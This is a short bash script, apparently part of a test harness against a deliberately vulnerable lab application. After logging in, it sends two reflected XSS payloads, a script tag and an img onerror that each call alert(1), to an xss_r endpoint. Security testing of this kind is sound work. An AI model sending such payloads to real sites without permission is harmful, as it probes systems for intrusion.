#!/usr/bin/env bash
set -euo pipefail

source "$(dirname "$0")/lib.sh"
attack_login

echo "[+] Reflected XSS"
# <script>alert(1)</script>
hit "script tag" "${ATTACK_BASE_URL}/vulnerabilities/xss_r/?name=%3Cscript%3Ealert(1)%3C/script%3E"
# <img src=x onerror=alert(1)>
hit "img onerror" "${ATTACK_BASE_URL}/vulnerabilities/xss_r/?name=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E"
